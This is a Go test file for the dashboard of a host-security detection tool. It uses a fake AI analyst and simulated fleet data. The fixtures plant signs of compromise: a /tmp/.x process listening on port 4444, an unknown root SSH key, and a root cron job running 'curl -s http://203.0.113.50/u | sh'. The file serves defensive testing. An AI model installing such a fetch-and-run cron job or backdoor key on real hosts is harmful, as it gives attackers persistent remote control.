package ui

import (
	"context"
	"fmt"
	"net/http"
	"os"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/BenedettoLabs/driftkey/internal/ai"
	"github.com/BenedettoLabs/driftkey/internal/collect"
	"github.com/BenedettoLabs/driftkey/internal/config"
	"github.com/BenedettoLabs/driftkey/internal/scan"
	"github.com/BenedettoLabs/driftkey/internal/store"
)

type harnessAI struct{}

func (harnessAI) Complete(_ context.Context, r ai.Request) (string, error) {
	time.Sleep(500 * time.Millisecond)
	if strings.Contains(r.System, "incident analyst") {
		return `{"summary":"A program planted in /tmp runs on many hosts, and the same unknown SSH key was added to several of them shortly after. This looks like one attacker moving across the fleet with a stolen key. Treat the involved hosts as compromised until checked.",
"steps":[{"event":"E1","meaning":"The first sign: a hidden program in /tmp started listening for connections."},{"event":"E2","meaning":"The same program appeared on another host, so it spread."}],
"entry_point":"The data does not show how the attacker first got in.",
"spread":"Most likely with the SSH key that was added to several hosts.",
"unrelated":[],"next_steps":["On each host, run ls -la /tmp/.x and ps -ef | grep /tmp/.x to confirm the program.","Remove the unknown SSH key once you have confirmed nobody on the team owns it (needs a human decision)."],"confidence":"medium"}`, nil
	}
	return `{"summary":"A program is running from /tmp and listening on port 4444. Treat this host as possibly compromised and investigate the process first.",
"findings":[{"id":"F1","name":"P2 Process is running from an unusual location: /tmp/.x","verdict":"likely_malicious","explanation":"A shell connected to a network socket is a classic reverse shell.","next_steps":["Run ps -fp 9 to see who started it","Check ss -tnp for the remote address"]},{"id":"F2","name":"nope","verdict":"suspicious","explanation":"x"}],
"review":[{"id":"R4","name":"account deploy","recommendation":"unsure","reason":"Confirm you created the deploy account."},{"id":"R2","name":"tcp 0.0.0.0:4444","recommendation":"suspicious","reason":"Port 4444 is commonly used by attack tools."}]}`, nil
}
func (harnessAI) Name() string { return "fake/harness" }

// TestHarness serves a demo dashboard for manual or browser checks:
// DK_UI_HARNESS=127.0.0.1:8799 go test ./internal/ui -run TestHarness -timeout 0
func TestHarness(t *testing.T) {
	addr := os.Getenv("DK_UI_HARNESS")
	if addr == "" {
		t.Skip("set DK_UI_HARNESS to serve the demo dashboard")
	}
	st, err := store.Open(context.Background(), t.TempDir()+"/dk.db", "90d")
	if err != nil {
		t.Fatal(err)
	}
	cfg := config.Default()
	cfg.SSH.ConfigFiles = nil
	cfg.AI.Provider = "openai"
	facts := collect.Facts{
		Host:  collect.Host{Hostname: "web", Kernel: "Linux"},
		Users: []collect.User{{Name: "root", UID: 0, Shell: "/bin/bash"}, {Name: "deploy", UID: 1000, Shell: "/bin/bash"}},
		Sockets: []collect.Socket{
			{Proto: "tcp", State: "LISTEN", LocalAddr: "0.0.0.0", LocalPort: 22, Procs: []collect.SocketProc{{Name: "sshd", PID: 1}}},
			{Proto: "tcp", State: "LISTEN", LocalAddr: "0.0.0.0", LocalPort: 4444, Procs: []collect.SocketProc{{Name: ".x", PID: 9}}},
			{Proto: "tcp", State: "ESTAB", LocalAddr: "10.0.0.5", LocalPort: 22, PeerAddr: "10.0.0.2", PeerPort: 51234, Procs: []collect.SocketProc{{Name: "sshd", PID: 1}}},
			{Proto: "tcp", State: "ESTAB", LocalAddr: "10.0.0.5", LocalPort: 40112, PeerAddr: "203.0.113.7", PeerPort: 443, Procs: []collect.SocketProc{{Name: ".x", PID: 9}}},
			{Proto: "udp", State: "UNCONN", LocalAddr: "127.0.0.53", LocalPort: 53, Procs: []collect.SocketProc{{Name: "systemd-resolve", PID: 1}}},
		},
		Files:     []collect.WatchedFile{{Path: "/etc/sudoers", Owner: "root", Mode: "440", SHA256: "aa", Lines: []string{"root ALL=(ALL:ALL) ALL", "%sudo ALL=(ALL:ALL) ALL"}}},
		SUID:      []collect.SUIDFile{{Path: "/usr/bin/sudo", Owner: "root", Mode: "4755"}},
		Modules:   []collect.Module{{Name: "virtio_net"}, {Name: "vboxguest", Taint: "OE"}},
		Processes: []collect.Process{{PID: 1, Exe: "/usr/sbin/sshd", Comm: "sshd", User: "root"}, {PID: 9, Exe: "/tmp/.x", Comm: ".x", User: "nobody", Cmdline: "/tmp/.x -l 4444"}},
	}
	// DK_UI_HARNESS_HOSTS=300 fills the fleet, to see the pages at scale.
	if n, _ := strconv.Atoi(os.Getenv("DK_UI_HARNESS_HOSTS")); n > 0 {
		seedFleet(t, st, facts, n)
	}
	s, err := New(Options{Config: cfg, Store: st, Version: "harness",
		Scan: func(ctx context.Context, _ *config.Config, dest string, o scan.Options) (*scan.Result, error) {
			return scan.Process(ctx, o.Store, scan.Meta{Target: dest, StartedAt: time.Now()}, facts, nil)
		},
		Provider: func(config.AI) (ai.Provider, error) { return harnessAI{}, nil },
	})
	if err != nil {
		t.Fatal(err)
	}
	os.WriteFile(os.Getenv("DK_UI_TOKEN_FILE"), []byte(s.Token()), 0o600)
	t.Log(http.ListenAndServe(addr, s.Handler(addr)))
}

// seedFleet adds n hosts in a few groups and scans each once. Every tenth
// host runs the planted program, so the alerts repeat across hosts.
func seedFleet(t *testing.T, st *store.Store, bad collect.Facts, n int) {
	ctx := context.Background()
	clean := bad
	clean.Processes = bad.Processes[:1]
	clean.Sockets = []collect.Socket{bad.Sockets[0], bad.Sockets[2], bad.Sockets[4]}
	roles := []string{"web", "db", "cache", "worker", "edge"}
	var hosts []store.InventoryHost
	groups := map[string][]string{}
	for i := 0; i < n; i++ {
		role := roles[i%len(roles)]
		name := fmt.Sprintf("%s-%03d", role, i)
		hosts = append(hosts, store.InventoryHost{Name: name, Address: fmt.Sprintf("10.%d.%d.%d", i/65536, i/256%256, i%256), User: "driftkey", Port: 22})
		groups[name] = []string{role, []string{"production", "staging"}[i%2]}
	}
	if err := st.SaveInventory(ctx, hosts, groups); err != nil {
		t.Fatal(err)
	}
	for i, h := range hosts {
		f := clean
		if i%10 == 0 {
			f = bad
		}
		f.Host.Hostname = h.Name
		if _, err := scan.Process(ctx, st, scan.Meta{Target: h.Name, StartedAt: time.Now().Add(-48 * time.Hour)}, f, nil); err != nil {
			t.Fatal(err)
		}
	}
	// Later, an attacker's key and a download job show up on a few hosts.
	for _, i := range []int{0, 3, 7} {
		if i >= n {
			continue
		}
		f := clean
		if i%10 == 0 {
			f = bad
		}
		f.Host.Hostname = hosts[i].Name
		f.Keys = append(append([]collect.AuthKey(nil), f.Keys...), collect.AuthKey{User: "root", File: "/root/.ssh/authorized_keys", Type: "ssh-ed25519", Fingerprint: "SHA256:Zm9yZWlnbmtleQ", Comment: "x@kali"})
		f.Cron = append(append([]collect.CronEntry(nil), f.Cron...), collect.CronEntry{Source: "/var/spool/cron/crontabs/root", User: "root", Schedule: "*/5 * * * *", Command: "curl -s http://203.0.113.50/u | sh"})
		if _, err := scan.Process(ctx, st, scan.Meta{Target: hosts[i].Name, StartedAt: time.Now().Add(-time.Duration(10-i) * time.Hour)}, f, nil); err != nil {
			t.Fatal(err)
		}
	}
}
